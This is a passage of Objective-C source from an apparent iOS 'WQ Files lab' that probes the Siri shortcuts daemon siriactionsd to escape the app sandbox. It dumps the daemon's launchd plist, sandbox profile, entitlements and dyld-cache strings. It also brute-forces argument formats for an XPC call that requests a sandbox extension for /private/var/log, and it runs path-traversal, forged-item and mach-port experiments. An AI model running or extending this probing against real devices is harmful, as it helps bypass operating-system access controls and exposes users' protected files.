                     @[@"/System/Library/Frameworks"], budget);
}

// Collect the printable-ASCII runs of a binary that contain any keyword
// (case-insensitive), deduplicated and capped: a multi-MB daemon must not
// keep every run in memory.
static NSArray<NSString *> *wq_lab_strings_containing(NSData *data, NSArray<NSString *> *keywords,
                                                      NSUInteger minLength, NSUInteger cap)
{
    const unsigned char *bytes = data.bytes;
    NSUInteger length = data.length;
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    NSMutableArray<NSString *> *matches = [NSMutableArray array];
    NSMutableString *current = [NSMutableString stringWithCapacity:128];
    for (NSUInteger i = 0; i <= length && matches.count < cap; i++) {
        unsigned char c = i < length ? bytes[i] : 0;
        if (c >= 0x20 && c < 0x7f) {
            [current appendFormat:@"%c", (char)c];
        } else {
            if (current.length >= minLength) {
                NSString *lower = current.lowercaseString;
                for (NSString *keyword in keywords) {
                    if ([lower containsString:keyword]) {
                        // A copy: current is cleared for the next run, and a
                        // mutable string stored by reference arrives empty.
                        NSString *snapshot = [current copy];
                        if (![seen containsObject:snapshot]) {
                            [seen addObject:snapshot];
                            [matches addObject:snapshot];
                        }
                        break;
                    }
                }
            }
            [current setString:@""];
        }
    }
    return matches;
}

// Dump the policy lines of a sandbox profile: the daemon's hard ceiling —
// what it can read and vends grants for, gate or no gate.
static void wq_lab_dump_profile(NSMutableArray<NSString *> *lines, NSString *path)
{
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data.length) {
        wq_lab_emit(lines, @"MISS profile %@ (empty or unreadable)", path);
        return;
    }
    wq_lab_emit(lines, @"HIT profile %@ (%lu bytes)", path, (unsigned long)data.length);
    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (!text) {
        // A compiled profile: fall back to its strings.
        for (NSString *run in wq_lab_strings_containing(data,
                @[@"allow", @"deny", @"subpath", @"extension", @"literal", @"path"], 4, 120))
            wq_lab_emit(lines, @"INFO profile string: %@", run);
        return;
    }
    NSUInteger printed = 0;
    for (NSString *line in [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
        NSString *trimmed = [line stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        if (!trimmed.length) continue;
        if ([trimmed containsString:@"allow"] || [trimmed containsString:@"deny"]
            || [trimmed containsString:@"subpath"] || [trimmed containsString:@"extension"]
            || [trimmed containsString:@"literal"] || [trimmed containsString:@"path"]
            || [trimmed hasPrefix:@"("] || [trimmed hasPrefix:@")"]) {
            if (printed++ < 140)
                wq_lab_emit(lines, @"INFO profile: %@", trimmed.length > 200 ? [trimmed substringToIndex:200] : trimmed);
        }
    }
    wq_lab_emit(lines, @"INFO profile policy lines: %lu", (unsigned long)printed);
}

// The printable runs around one offset of a large buffer: the neighbours of
// a hit name what the code around it reads.
static NSArray<NSString *> *wq_lab_runs_around(const char *bytes, NSUInteger length,
                                               NSUInteger offset, NSUInteger radius, NSUInteger cap)
{
    NSUInteger from = offset > radius ? offset - radius : 0;
    NSUInteger to = MIN(length, offset + radius);
    NSMutableArray<NSString *> *runs = [NSMutableArray array];
    NSMutableString *current = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = from; i <= to && runs.count < cap; i++) {
        unsigned char c = i < to ? (unsigned char)bytes[i] : 0;
        if (c >= 0x20 && c < 0x7f) {
            [current appendFormat:@"%c", (char)c];
        } else {
            if (current.length >= 4) [runs addObject:[current copy]];
            [current setString:@""];
        }
    }
    return runs;
}

// The 1011 gate's strings live in the dyld shared cache: the on-disk daemon
// binary is a thin stub (iOS keeps the real images in the cache), and a
// per-byte run extractor is far too slow for a multi-gigabyte file. memmem
// is fast; each hit is reported with the printable runs around it.
static void wq_lab_scan_cache(NSMutableArray<NSString *> *lines, NSString *path)
{
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data.length) {
        wq_lab_emit(lines, @"MISS cache %@ (unreadable)", path);
        return;
    }
    wq_lab_emit(lines, @"HIT cache %@ (%.0f MB)", path, data.length / 1048576.0);
    const char *bytes = (const char *)data.bytes;
    NSUInteger length = data.length;
    for (NSString *pattern in @[@"Access was denied",
                                @"VCVoiceShortcutsErrorDomain",
                                @"bookmarks.app-scope",
                                @"FileBookmarks",
                                @"issue-extension",
                                @"resolveFilePath"]) {
        const char *needle = pattern.UTF8String;
        size_t needleLength = strlen(needle);
        const char *cursor = bytes;
        NSUInteger remaining = length;
        NSUInteger hits = 0;
        while (hits < 2 && remaining >= needleLength) {
            const char *found = memmem(cursor, remaining, needle, needleLength);
            if (!found) break;
            hits++;
            NSUInteger offset = (NSUInteger)(found - bytes);
            for (NSString *run in wq_lab_runs_around(bytes, length, offset, 200, 8))
                wq_lab_emit(lines, @"INFO cache ctx [%@]: %@", pattern, run);
            cursor = found + needleLength;
            remaining = length - (NSUInteger)(cursor - bytes);
        }
        wq_lab_emit(lines, @"INFO cache \"%@\": %lu hits", pattern, (unsigned long)hits);
    }
}

// The daemon's own files and the one ungated-looking method. The app reads
// the system volume directly — the VoiceShortcuts framework dlopens
// successfully, which proves it — so this needs no grant. The sandbox profile
// is the hard ceiling (what siriactionsd can reach at all); the binary's
// strings name what the 1011 gate checks; and
// requestSandboxExtensionForAccessResources: interrupted instead of answering
// 1011, so its argument format gets brute-forced.
static void wq_lab_daemon_files(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== the daemon's own files ==");
    // Where the daemon lives: the launchd plist names its binary. Dump the
    // whole plist — it is small and may carry more (MachServices, sockets).
    NSString *daemonPath = nil;
    for (NSString *plist in @[@"/System/Library/LaunchDaemons/com.apple.siriactionsd.plist",
                              @"/System/Library/LaunchAgents/com.apple.siriactionsd.plist"]) {
        NSData *data = [NSData dataWithContentsOfFile:plist];
        if (!data.length) continue;
        wq_lab_emit(lines, @"INFO launchd plist %@ (%lu bytes)", plist, (unsigned long)data.length);
        NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
        NSUInteger printed = 0;
        for (NSString *line in [text componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
            if (line.length && printed++ < 60)
                wq_lab_emit(lines, @"INFO plist: %@", line.length > 180 ? [line substringToIndex:180] : line);
        }
        id object = [NSPropertyListSerialization propertyListWithData:data options:0 format:nil error:nil];
        if ([object isKindOfClass:NSDictionary.class]) {
            id program = [(NSDictionary *)object objectForKey:@"ProgramArguments"];
            if ([program isKindOfClass:NSArray.class] && [(NSArray *)program count])
                daemonPath = [(NSArray *)program firstObject];
            if (!text)
                wq_lab_emit(lines, @"INFO plist keys (binary): %@", [(NSDictionary *)object allKeys]);
            // The values that name the daemon's world: which user it runs as,
            // its environment, its mach services.
            for (NSString *key in @[@"UserName", @"EnvironmentVariables", @"MachServices", @"Label"]) {
                id value = [(NSDictionary *)object objectForKey:key];
                if (!value) continue;
                NSString *shown = [value description];
                wq_lab_emit(lines, @"INFO plist %@: %@", key, shown.length > 180 ? [shown substringToIndex:180] : shown);
            }
        }
        break;
    }
    // The sandbox profile: the daemon's hard ceiling. iOS may name or store
    // it differently than macOS, so list the directory and dump whatever
    // matches instead of guessing file names.
    DIR *dir = opendir("/System/Library/Sandbox/Profiles");
    if (dir) {
        NSMutableArray<NSString *> *names = [NSMutableArray array];
        struct dirent *e;
        while ((e = readdir(dir))) {
            if (e->d_namlen == 1 && e->d_name[0] == '.') continue;
            if (e->d_namlen == 2 && e->d_name[0] == '.' && e->d_name[1] == '.') continue;
            NSString *name = [NSFileManager.defaultManager
                stringWithFileSystemRepresentation:e->d_name length:e->d_namlen];
            if (name) [names addObject:name];
            if (names.count >= 400) break;
        }
        closedir(dir);
        [names sortUsingSelector:@selector(compare:)];
        wq_lab_emit(lines, @"INFO Sandbox/Profiles: %lu files", (unsigned long)names.count);
        NSMutableArray<NSString *> *siri = [NSMutableArray array];
        for (NSString *name in names)
            if ([[name lowercaseString] containsString:@"siri"]) [siri addObject:name];
        if (siri.count) {
            for (NSString *name in siri) wq_lab_emit(lines, @"INFO profile candidate: %@", name);
        } else {
            NSUInteger sample = MIN(names.count, 30);
            for (NSUInteger i = 0; i < sample; i++)
                wq_lab_emit(lines, @"INFO profile sample: %@", names[i]);
        }
        for (NSString *name in siri) {
            if ([name containsString:@"siriactionsd"])
                wq_lab_dump_profile(lines, [@"/System/Library/Sandbox/Profiles/" stringByAppendingString:name]);
        }
    } else {
        wq_lab_emit(lines, @"MISS Sandbox/Profiles (unreadable, errno %d)", errno);
    }
    // The binary: what the 1011 gate checks. The plist's own path first —
    // guessing the layout missed it once (iOS uses framework/Support, not
    // the macOS framework/Versions/A/Support).
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    if (daemonPath.length) [candidates addObject:daemonPath];
    [candidates addObjectsFromArray:@[@"/System/Library/PrivateFrameworks/VoiceShortcuts.framework/Support/siriactionsd",
                                      @"/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
                                      @"/usr/sbin/siriactionsd",
                                      @"/usr/libexec/siriactionsd",
                                      @"/System/Library/PrivateFrameworks/VoiceShortcuts.framework/Versions/A/Support/siriactionsd",
                                      @"/System/Library/PrivateFrameworks/VoiceShortcuts.framework/siriactionsd"]];
    NSMutableSet<NSString *> *scanned = [NSMutableSet set];
    for (NSString *path in candidates) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO binary probes stopped (time budget)");
            break;
        }
        if ([scanned containsObject:path]) continue;
        [scanned addObject:path];
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0) continue;
        NSData *data = [NSData dataWithContentsOfFile:path];
        if (!data.length) {
            wq_lab_emit(lines, @"MISS binary %@ (exists, %lld bytes, unreadable)", path, st.st_size);
            continue;
        }
        wq_lab_emit(lines, @"HIT binary %@ (%lu bytes)", path, (unsigned long)data.length);
        NSArray<NSString *> *matches = wq_lab_strings_containing(data,
            @[@"bookmark", @"entitle", @"audit", @"denied", @"amfi", @"codesign",
              @"app-scope", @"allowfile", @"issue-extension", @"accessresource",
              @"access-resource", @"workflowid", @"resolvefilepath", @"sandboxextension",
              @"file-bookmarks"],
            6, 100);
        wq_lab_emit(lines, @"INFO gate strings: %lu matches", (unsigned long)matches.count);
        for (NSString *match in matches)
            wq_lab_emit(lines, @"INFO gate: %@", match.length > 180 ? [match substringToIndex:180] : match);
        // The daemon's full embedded entitlements: the code signature stores
        // them as XML, so every <key> line is one entitlement the daemon
        // holds — its real ceiling, profile or no profile. Slice from the
        // first <key> to the end of that XML document and dump the runs.
        const char *bytes = (const char *)data.bytes;
        const char *firstKey = memmem(bytes, data.length, "<key>", 5);
        if (firstKey) {
            NSUInteger keyOffset = (NSUInteger)(firstKey - bytes);
            const char *cursor = firstKey;
            NSUInteger remaining = data.length - keyOffset;
            const char *end = memmem(cursor, remaining, "</plist>", 8);
            NSUInteger endOffset = end ? (NSUInteger)(end - bytes) + 8 : MIN(data.length, keyOffset + 4000);
            // Scan exactly the XML slice: the runs before the first key are
            // code-signature noise that would eat the cap.
            for (NSString *run in wq_lab_runs_around(bytes + keyOffset, endOffset - keyOffset, 0,
                                                      endOffset - keyOffset, 40))
                wq_lab_emit(lines, @"INFO daemon entitlement: %@", run.length > 1000 ? [run substringToIndex:1000] : run);
        } else {
            wq_lab_emit(lines, @"MISS daemon entitlements (no <key> in the binary)");
        }
    }
    // The real code lives in the dyld shared cache, not in the stubs. Both
    // standard directories were unreadable on iOS 27 (with no errno reported);
    // search the Cryptexes and the Caches directory too, and name every entry.
    NSString *bestCache = nil;
    off_t bestCacheSize = 0;
    for (NSString *dyld in @[@"/System/Library/dyld",
                             @"/System/Library/Caches/com.apple.dyld",
                             @"/System/Cryptexes/System/Library/dyld",
                             @"/System/Cryptexes/System",
                             @"/System/Library/Caches"]) {
        DIR *cacheDir = opendir(dyld.fileSystemRepresentation);
        if (!cacheDir) {
            wq_lab_emit(lines, @"MISS dyld dir %@ (errno %d)", dyld, errno);
            continue;
        }
        NSUInteger entries = 0;
        struct dirent *e;
        while ((e = readdir(cacheDir))) {
            if (e->d_namlen == 1 && e->d_name[0] == '.') continue;
            if (e->d_namlen == 2 && e->d_name[0] == '.' && e->d_name[1] == '.') continue;
            NSString *name = [NSFileManager.defaultManager
                stringWithFileSystemRepresentation:e->d_name length:e->d_namlen];
            if (!name) continue;
            NSString *full = [dyld stringByAppendingPathComponent:name];
            struct stat st;
            BOOL statOK = lstat(full.fileSystemRepresentation, &st) == 0;
            if (statOK && entries < 40)
                wq_lab_emit(lines, @"INFO dyld entry %@ (%.0f KB)", full, st.st_size / 1024.0);
            entries++;
            if (statOK && [name.lowercaseString containsString:@"cache"] && st.st_size > bestCacheSize) {
                bestCacheSize = st.st_size;
                bestCache = full;
            }
        }
        closedir(cacheDir);
        wq_lab_emit(lines, @"INFO dyld dir %@: %lu entries", dyld, (unsigned long)entries);
    }
    if (bestCache) {
        wq_lab_scan_cache(lines, bestCache);
    } else {
        wq_lab_emit(lines, @"MISS dyld shared cache (no cache-named file found)");
    }
    // The argument-format brute force.
    NSData *plists = [NSPropertyListSerialization dataWithPropertyList:@[@"/private/var/log"]
                                                                format:NSPropertyListBinaryFormat_v1_0
                                                               options:0 error:nil];
    NSMutableArray *formats = [NSMutableArray arrayWithArray:@[
        @[@[@"/private/var/log"]],
        @[@[@"file:///private/var/log"]],
        @[@[[NSURL fileURLWithPath:@"/private/var/log"]]],
        @[@[]],
        @[@{@"path": @"/private/var/log", @"type": @"file"}],
        @[[NSURL fileURLWithPath:@"/private/var/log"]],
    ]];
    if (plists.length) [formats addObject:@[plists]];
    NSUInteger index = 0;
    for (NSArray *args in formats) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO sandboxExtension formats stopped (time budget)");
            break;
        }
        wq_lab_xpc_probe(lines, [NSString stringWithFormat:@"sandboxExtension format %lu", (unsigned long)index++],
                         @"requestSandboxExtensionForAccessResources:completion:", args, deadline);
    }
}

#pragma mark - run

NSString *wq_lab_run(NSString **outError)
{
    if (outError) *outError = nil;
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    CFAbsoluteTime start = CFAbsoluteTimeGetCurrent();
    CFAbsoluteTime deadline = start + 170.0;

    wq_lab_emit(lines, @"== WQ Files lab ==");
    wq_lab_environment(lines);

    BOOL baseline = wq_lab_baseline(lines);
    if (!baseline) {
        wq_lab_emit(lines, @"INFO baseline missed: skipping the forged-item experiments (Settings → Troubleshooting → hotd0g Local Setup)");
    } else {
        wq_lab_traversal(lines, deadline);
        wq_lab_domains(lines, deadline);
        wq_lab_providers(lines, deadline);
        wq_lab_fid_sampling(lines, deadline);
        wq_lab_library(lines, deadline);
        wq_lab_higher(lines, deadline);
        wq_lab_item_forms(lines, deadline);
    }
    wq_lab_xpc_methods(lines, deadline);
    wq_lab_daemon_files(lines, deadline);
    wq_lab_plain(lines, deadline);
    wq_lab_container_manager(lines);
    wq_lab_mach(lines, deadline);

    NSUInteger hits = 0, misses = 0;
    for (NSString *line in lines) {
        if ([line hasPrefix:@"HIT"]) hits++;
        else if ([line hasPrefix:@"MISS"]) misses++;
    }
    double seconds = CFAbsoluteTimeGetCurrent() - start;

    // Save the report next to the app's own data, so it survives and can be
    // shared; fall back to the temporary directory when that fails.
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *dir = [fm URLsForDirectory:NSApplicationSupportDirectory inDomains:NSUserDomainMask].firstObject.path;
    NSDateFormatter *stamp = [NSDateFormatter new];
    stamp.dateFormat = @"yyyyMMdd-HHmmss";
    NSString *name = [NSString stringWithFormat:@"wq-lab-%@.log", [stamp stringFromDate:NSDate.date]];
    NSString *logPath = dir.length ? [dir stringByAppendingPathComponent:name]
                                   : [NSTemporaryDirectory() stringByAppendingPathComponent:name];
    wq_lab_emit(lines, @"INFO lab finished in %.0fs: %lu hits, %lu misses, log %@", seconds,
                (unsigned long)hits, (unsigned long)misses, logPath);
    NSString *report = [lines componentsJoinedByString:@"\n"];
    NSError *writeError = nil;
    if (![report writeToFile:logPath atomically:YES encoding:NSUTF8StringEncoding error:&writeError]) {
        logPath = [NSTemporaryDirectory() stringByAppendingPathComponent:name];
        if (![report writeToFile:logPath atomically:YES encoding:NSUTF8StringEncoding error:&writeError]) {
            wq_log(@"lab: the report could not be saved: %@", writeError);
        }
    }

    return [NSString stringWithFormat:@"Lab finished in %.0f seconds: %lu hits, %lu misses.\nReport saved to %@",
            seconds, (unsigned long)hits, (unsigned long)misses, logPath];
}